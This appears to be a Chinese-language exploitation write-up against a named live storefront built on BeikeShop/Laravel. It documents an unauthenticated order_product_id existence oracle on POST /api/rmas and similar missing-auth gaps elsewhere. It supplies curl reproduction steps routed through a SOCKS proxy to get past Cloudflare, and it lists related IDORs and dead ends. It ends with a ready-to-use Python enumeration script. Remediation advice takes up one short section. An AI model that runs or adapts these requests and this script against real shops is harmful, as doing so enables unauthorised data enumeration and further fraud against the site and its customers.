# BeikeShop/Laravel Shop API `POST /api/rmas` 漏挂鉴权中间件 → `order_product_id` 跨用户存在性枚举 oracle

## 一、定性（先读，避免误升级）

同一应用内**中间件顺序缺陷 + 鉴权分层不一致**：

| 方法 | 路径 | 匿名响应 | 说明 |
|---|---|---|---|
| POST | `/api/rmas` | **422 / 136B** 或 **500 / 64–73B** | 穿过鉴权层直达控制器；`exists:order_products,id` 校验先跑，通过后读虚拟属性在 `null` 上崩溃 |
| PUT | `/api/me` | **500 / 43B** 或 **422 / 105B** | 同型缺 auth 中间件 |
| PUT | `/api/carts/select` \| `/unselect` | **200 / 160B** `{"status":"success",...}` | 独立字面路由，空体即 success |
| PUT | `/api/carts/quantity` | 422 / 174B `The SKU ID field is required. (and 1 more error)` | 通配 `{id}` 路由，有校验层（对照） |

核心结论：**`POST /api/rmas` 零凭据可达，且天然是一个 `order_product_id` 存在性 oracle** —— 不存在的外键被表单校验拒（422/136B），存在的外键通过校验后进入控制器读模型属性、在 `auth()->user()` 为 null 时抛框架内部异常（500/64B 或 73B）。状态码与响应字节双可分，7 档稳定复现。

定级 **medium**（归类 auth-validate control → 落库 category = auth-bypass）。

**为什么值这个级**：
- 零凭据可跨用户枚举真实 `order_product` ID，泄漏业务规模与 ID 空间；
- 为 RMA → 补发 → 发卡链路提供精确入口（先知道哪些 `order_product_id` 真实存在，再谈归属/状态绕过）；
- 暴露「**校验层排在鉴权层之前**」的中间件顺序缺陷与 `Beike\Models\*` ORM 异常语义；
- 修正了旧结论「RMA 五条路由全在 account+shop_auth 鉴权组内、仅登录态可达」——实测 `/api/rmas` 零 Cookie 可达。

**当前不可升级的证据（如实）**：未取到任何卡号 / CDKEY / 兑换凭证，未创建任何业务数据。所有写请求均为空体或**必然不存在的外键**，controller 在读取虚拟属性时即崩溃，不可能落库。

---

## 二、前置条件

- **零账号、零 Cookie、零 `Bksessionid`、零 Origin。**
- 出网可达目标。**通道是本目标最大的坑**：直连 Cloudflare 边缘回 `403 / 548`，需经可用出口（本例 `socks5h://127.0.0.1:1080`）。python 侧务必 `requests.Session(); s.trust_env=False` 并显式设 `proxies`，否则环境变量代理会把结论污染成假阴性。
- 请求头必须带 `Accept: application/json` —— 不带则回落 HTML 分支，回 `302` 跳站点根，看不到任何判据。
- 建议请求间隔 ≥1.4s、串行单发（并发会引入连接层噪声，且对目标不友好）。

---

## 三、复现步骤（0 → 5 顺序不能颠倒）

### 0) 正控 / 负控（必做，否则阴性结论无效）

```bash
T=https://store.hctopup.com
P='--socks5-hostname 127.0.0.1:1080'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sS -k $P -A "$UA" "$T/api/products?page=1&per_page=1" \
     -H 'Accept: application/json' -o /dev/null -w 'pos=%{http_code}/%{size_download}\n'
# 期望 200 / 约 2033B   ← 证明出口可用、站是活的、JSON API 正常

curl -sS -k $P -A "$UA" "$T/api/zzq$RANDOM" \
     -H 'Accept: application/json' -o /dev/null -w 'neg=%{http_code}/%{size_download}\n'
# 期望 nginx 原生 404   ← 证明随机路径确实不存在，不是全站 catch-all
```

**路由存在性 oracle（辅助，判定写路由有没有被通配吞掉）**：

```bash
curl -sS -k $P -X OPTIONS -D- -o /dev/null "$T/api/carts"
#   200  Allow: GET,HEAD,POST   ← 真实写路由
curl -sS -k $P -X OPTIONS -D- -o /dev/null "$T/api/zzq$RANDOM"
#   200  Allow: GET,HEAD        ← 不存在（Laravel 统一 200，Allow 不含写方法）
```

> 判据：`Allow` 里出现 `POST/PUT` = 该路径有写路由；恒 `GET,HEAD` = 不存在。先自证「随机路径也回 200 + GET,HEAD」，否则这条判据不可用。

### 1) 主判据：`POST /api/rmas` 零凭据穿透 + 三态分叉

```bash
H=(-H 'Content-Type: application/json' -H 'Accept: application/json')

# A. 不存在的外键
curl -sS -k $P -X POST "$T/api/rmas" "${H[@]}" \
  --data '{"order_product_id":999999999,"quantity":1,"opened":0,"rma_reason_id":1,"type":"refund"}' \
  -w '\n[%{http_code} %{size_download}]\n'
# → HTTP 422 / 136B
#   {"code":422,"message":"The selected Order Product is invalid.",
#    "errors":{"order_product_id":["The selected Order Product is invalid."]}}

# B. 存在的外键（中等 id）
curl -sS -k $P -X POST "$T/api/rmas" "${H[@]}" \
  --data '{"order_product_id":100,"quantity":1,"opened":0,"rma_reason_id":1,"type":"refund"}' \
  -w '\n[%{http_code} %{size_download}]\n'
# → HTTP 500 / 64B
#   {"code":500,"message":"Attempt to read property \"id\" on null"}

# C. 存在的外键（小 id）
curl -sS -k $P -X POST "$T/api/rmas" "${H[@]}" \
  --data '{"order_product_id":1,"quantity":1,"opened":0,"rma_reason_id":1,"type":"refund"}' \
  -w '\n[%{http_code} %{size_download}]\n'
# → HTTP 500 / 73B
#   {"code":500,"message":"Attempt to read property \"customer_id\" on null"}
```

**为什么这三条就能定性**：

1. `200/422/500` 而不是 `401/403/419` ⇒ 请求已穿过路由与中间件栈，进入控制器方法体；
2. 报错文案是 **PHP/Laravel 层的属性访问异常原文**，且 `customer_id` 变体出现在 `id` 之后 ⇒ `auth()->user()` 为 `null`，即**该路由没挂 auth 中间件**；
3. 同一请求体、**唯一变量是 `order_product_id`**，`422 → 500` 的分叉只可能来自 `exists:order_products,id` 校验结果 ⇒ 存在性判定成立。

### 2) 稳定性复测（7 档，逐个单发，间隔 1.4s）

```bash
for id in 999999999 999999998 1 100 500 1000 5000; do
  curl -sS -k $P -X POST "$T/api/rmas" "${H[@]}" \
    --data "{\"order_product_id\":$id,\"quantity\":1,\"opened\":0,\"rma_reason_id\":1,\"type\":\"refund\"}" \
    -o /dev/null -w "id=$id -> %{http_code} %{size_download}\n"
  sleep 1.4
done
```

实测输出：

```
id=999999999 -> 422 136   (不存在)
id=999999998 -> 422 136   (不存在)
id=1         -> 500 73    (存在)
id=100       -> 500 64    (存在)
id=500       -> 500 64    (存在)
id=1000      -> 500 64    (存在)
id=5000      -> 422 136   (不存在)
```

⇒ 状态码（422 vs 500）与字节数（136 vs 64/73）双双可分，边界稳定落在 **1000 ~ 5000** 之间。

### 3) 反证：HTML 分支证明不是网关伪造

```bash
curl -sS -k $P -X POST "$T/api/rmas" \
  -H 'Content-Type: application/json' \
  --data '{"order_product_id":999999999,"quantity":1,"opened":0,"rma_reason_id":1,"type":"refund"}' \
  -D- -o /dev/null
# → HTTP 302 / 346B
#   Location: https://store.hctopup.com
#   <!DOCTYPE html>... Redirecting to https://store.hctopup.com
```

**这一步不能省**：同一路径同一载荷，只要**去掉 `Accept: application/json`** 就回落成 Laravel 的未认证跳转。说明 JSON 分支的 422/500 是**控制器内部真实执行结果**，而不是网关/CF 层统一伪造的响应。

若反过来：HTML 分支也返回 422/500 ⇒ 该站是统一错误页，oracle 判据失效。

### 4) 第二处同型缺口：`PUT /api/me`

```bash
curl -sS -k $P -X PUT "$T/api/me" "${H[@]}" --data '{"name":"probe"}'
# → HTTP 500 / 43B  {"code":500,"message":"Attempt to read property \"id\" on null"}

curl -sS -k $P -X PUT "$T/api/me" "${H[@]}" --data ''
# → HTTP 422 / 105B {"code":422,"message":"The Email field is required.",
#                   "errors":{"email":["The Email field is required."]}}
```

形状与 `/api/rmas` 完全同构：**无 auth 中间件 + 校验层前置**。空体返回「Email 必填」证明校验器在身份解析前运行；带非空体则撞到 `auth()->user()->id` 空指针。

> ⚠️ 此端点语义是「改自己的资料」。**不要在匿名态发送任何可能被当作有效更新的完整字段组合**，本条目只用 `{"name":"<任意>"}` 和空体做探针。

### 5) 第三处：`/api/carts/select|unselect` 字面路由 + 无校验层

```bash
curl -sS -k $P -X PUT "$T/api/carts/select"   "${H[@]}" --data ''
# → HTTP 200 / 160B
#   {"status":"success","message":"Updated Successfully!",
#    "data":{"carts":[],"quantity":0,"quantity_all":0,"amount":0,
#            "amount_format":"$0.00","payment_methods":[...]}}

curl -sS -k $P -X PUT "$T/api/carts/unselect" "${H[@]}" --data ''
# → 同上

curl -sS -k $P -X PUT "$T/api/carts/quantity" "${H[@]}" --data ''
# → HTTP 422 / 174B {"code":422,"message":"The SKU ID field is required. (and 1 more error)"}
```

**判读**：`select/unselect` 空体即 `success`、不校验任何必填字段 ⇒ 是**独立字面路由**且无校验层；`quantity` 空体缺 `sku_id` ⇒ 那是通配 `{id}` 路由、有校验层。两者不能混为一谈（否则会把「字面路由」误判成「通配路由 + 缺校验」）。

---

## 四、判据汇总（三条同时成立才落库）

1. **零凭据可达**：`POST /api/rmas` 带 `Accept: application/json` 回 `422`/`500` 业务 JSON，**不是** `401/403/419`，也不是 CF 的 `403/548`；
2. **存在性分叉稳定**：同一请求体只改 `order_product_id`，`422 / 136B` ↔ `500 / 64–73B` 二态可复现，且 7 档以上重复测量一致；
3. **反证成立**：去掉 `Accept: application/json` 后回落 `302` 跳站点根（或至少回 HTML 而非同形 JSON），证明 JSON 分支确实穿过了鉴权层。

---

## 五、证伪条件（任一条成立即本结论不成立）

- **(a)** `order_product_id` 存在与不存在返回**同形同字节** ⇒ 无 oracle（实测 422/136B vs 500/64–73B，未触发）；
- **(b)** 零凭据 `POST /api/rmas` 返回 `302/401/419`（统一鉴权层拦截）⇒ 无缺口（实测穿透到 controller，未触发）；
- **(c)** `PUT /api/carts/select` 空体返回 `422` 缺 `sku_id` ⇒ 它只是通配 `{id}`（实测 200 success，未触发）；
- **(d)** `OPTIONS /api/<随机>` 也回写方法（`Allow` 含 POST/PUT）⇒ Allow 判据失效（实测恒 `GET,HEAD`，未触发）；
- **(e)** HTML 分支同样回 422/500 ⇒ 是统一错误页，非控制器真实执行（实测 302，未触发）。

---

## 六、影响边界（如实，别夸大）

**成立的危害**：
1. 零凭据枚举 `order_product` 真实 ID，泄漏业务规模与 ID 空间；
2. 为后续 RMA → 补发 → 发卡链路提供精确入口（先拿到真实 `order_product_id` 再谈归属/状态绕过）；
3. 暴露 ORM 异常语义（`Beike\Models\*`）与「**校验层在鉴权层之前**」的中间件顺序缺陷；
4. 修正旧结论「RMA 五条路由全在 account+shop_auth 鉴权组内」——`/api/rmas` 零 Cookie 可达。

**未成立的**（本目标实测）：
- 未取到任何卡号 / CDKEY / 兑换凭证；
- 未创建任何业务数据（所有写请求为空体或必然不存在的外键，controller 读虚拟属性即崩溃，不可能落库）；
- 未建立任何身份上下文，因此**不构成鉴权绕过（横向越权读/写）**，只是「鉴权缺失 + 校验层前置」导致的 oracle。

---

## 七、失败时的常见原因

| 现象 | 原因 |
|---|---|
| `403 / 548` 或 TLS 握手失败 | 直连 CF 边缘被拦；换可用出口（本例 `socks5h://127.0.0.1:1080`），python 记得 `trust_env=False` |
| `302 / 346B` 跳站点根 | 漏了 `Accept: application/json`，走了 HTML 分支 |
| `419 {"message":"CSRF token mismatch."}` | 该站补了 CSRF/会话门；本形态不适用（记录为已修复） |
| `401 / 403` | 已补 auth 中间件；本形态不适用 |
| 所有 id 都回 `422 / 136B` | `exists:order_products,id` 校验把全部值拒了 —— 可能是表为空、或 id 空间整体不在该区间；先用 `1` 做正控 |
| 所有 id 都回 `500` | `exists` 校验被移除或改成软校验 ⇒ 存在性判据失效，只能证「缺鉴权」不能证 oracle |
| 响应长度抖动大、偶发 502 | 并发过高或出口不稳；改串行 + 间隔 ≥1.4s |
| 用 `-H 'Accept: */*'` 拿到 302 | `*/*` 不被 Laravel 视为 JSON 期望；必须显式 `application/json` |

---

## 八、与同站其它条目的区分（别混判）

| 条目 | 端点 | 缺陷性质 |
|---|---|---|
| **本条** | `POST /api/rmas`、`PUT /api/me`、`PUT /api/carts/select\|unselect` | **Shop API 缺 auth 中间件 + 校验层前置 ⇒ order_product 存在性 oracle** |
| B2B 站缺鉴权 | `POST /carts`、`PUT\|DELETE /carts/{id}`、`PUT /checkout`、`POST /checkout/confirm`（**b2b 主机**） | 写入口零认证 + 回显异常 + cart_id 无归属校验 |
| Payssion 支付插件 | `POST /index.php/payssion/init` | 鉴权前解引用订单对象，回显金额 + api_key |
| 订单详情 IDOR | `GET /orders/{no}?email=` | 访问控制由 email 查询参数承担 |
| 交付确认 IDOR | `GET /dg/checked_success/{no}` | 零鉴权替任意订单完成邮箱确认 |
| cart locale 副作用 | `GET /api/carts` 缺 `locale` 头 | 读请求物理删除游客购物车行 |

> 本条与 B2B 那条**主机不同、端点不同、缺陷类型不同**（一个是 oracle，一个是写入口裸奔），不要合并。

---

## 九、本目标实测负面情报（别再重复挖）

- `POST /api/orders/{order_number}/confirm` 与 `.../pay`：无论订单号存在与否**一律** `No query results` ⇒ **不构成订单号存在性 oracle**，别再在这两个路由上花时间做订单枚举。
- `/api/orders/*` 家族的订单号 oracle 已走死；订单号判活请走 `GET /orders/{no}?email=`（见上表）或 `/dg/checked_success/{no}`。

---

## 十、修复建议

1. 给 `POST /api/rmas`、`PUT /api/me`、`PUT /api/carts/select|unselect` 显式挂 `auth:api`（与 account 组保持一致）；
2. 调整中间件顺序：**鉴权必须早于表单校验**（`exists:order_products,id` 这类外键校验不应在匿名态执行，否则天然成为枚举 oracle）；
3. 全局 `Handler::render` 对未捕获异常统一返回脱敏文案，禁止把 `Attempt to read property "x" on null` 这类框架内部语句回显给客户端；
4. `exists` 规则改为「当前用户可见范围内」的约束（`Rule::exists(...)->where('customer_id', auth()->id())`），从根上消除跨用户存在性判定。

---

## 十一、一键枚举脚本（改 BASE / 代理即复用）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""BeikeShop/Laravel Shop API POST /api/rmas —— order_product_id 零凭据存在性枚举
用法:
  PROXY=socks5h://127.0.0.1:1080 python3 rmas_order_product_oracle.py https://store.example.com 1-2000
  PROXY=socks5h://127.0.0.1:1080 python3 rmas_order_product_oracle.py https://store.example.com 1,100,500,1000,5000
判读:
  422 / 136B  -> 不存在
  500 / 64B   -> 存在 (id-on-null)
  500 / 73B   -> 存在 (customer_id-on-null)
  302         -> 出口/请求头问题，本次结论无效
"""
import os, sys, time, json
import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def parse_ids(spec: str):
    out = []
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "-" in part:
            a, b = part.split("-", 1)
            out.extend(range(int(a), int(b) + 1))
        else:
            out.append(int(part))
    return out


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return 2
    base = sys.argv[1].rstrip("/")
    ids = parse_ids(sys.argv[2])
    proxy = os.environ.get("PROXY", "")
    delay = float(os.environ.get("DELAY", "1.4"))

    s = requests.Session()
    s.trust_env = False                      # 关键：别让环境代理污染结论
    s.headers.update({
        "Content-Type": "application/json",
        "Accept": "application/json",        # 关键：不带就回落 HTML 302
        "User-Agent": UA,
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}

    url = base + "/api/rmas"
    hits, misses, errors = [], [], []

    for oid in ids:
        body = {"order_product_id": oid, "quantity": 1, "opened": 0,
                "rma_reason_id": 1, "type": "refund"}
        try:
            r = s.post(url, data=json.dumps(body), timeout=25)
        except Exception as e:               # 网络层问题不该被当成"不存在"
            errors.append((oid, repr(e)))
            print(f"id={oid:<10} ERR  {e!r}")
            time.sleep(delay)
            continue

        code, size, text = r.status_code, len(r.content), r.text
        if code == 422 and "Order Product is invalid" in text:
            misses.append(oid)
            verdict = "NOT-EXISTS"
        elif code == 500 and "on null" in text:
            hits.append(oid)
            verdict = "EXISTS    " + ("(customer_id)" if "customer_id" in text else "(id)")
        elif code in (301, 302):
            print(f"id={oid:<10} 3xx  -> 检查出口/Accept 头，本次结论无效")
            time.sleep(delay)
            continue
        elif code in (401, 403, 419):
            print(f"id={oid:<10} {code} -> 已补鉴权，本形态不适用")
            time.sleep(delay)
            continue
        else:
            errors.append((oid, f"{code}/{size}"))
            verdict = f"UNKNOWN {code}/{size}"

        print(f"id={oid:<10} {code}/{size:<5} {verdict}")
        time.sleep(delay)

    print("\n=== summary ===")
    print(f"exists ({len(hits)}): {hits[:50]}{' ...' if len(hits) > 50 else ''}")
    print(f"not-exists ({len(misses)})")
    print(f"unknown/err ({len(errors)}): {errors[:10]}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

**用法要点**：
- 先跑 `1,100,500,1000,5000` 五档确认二态可分，再放大范围；
- `DELAY` 默认 1.4s，别并发；
- 只读探测（必然不存在或触发 null 解引用），不构造可落库的完整 RMA；
- 想要更精确的边界，对 `1000–5000` 做二分。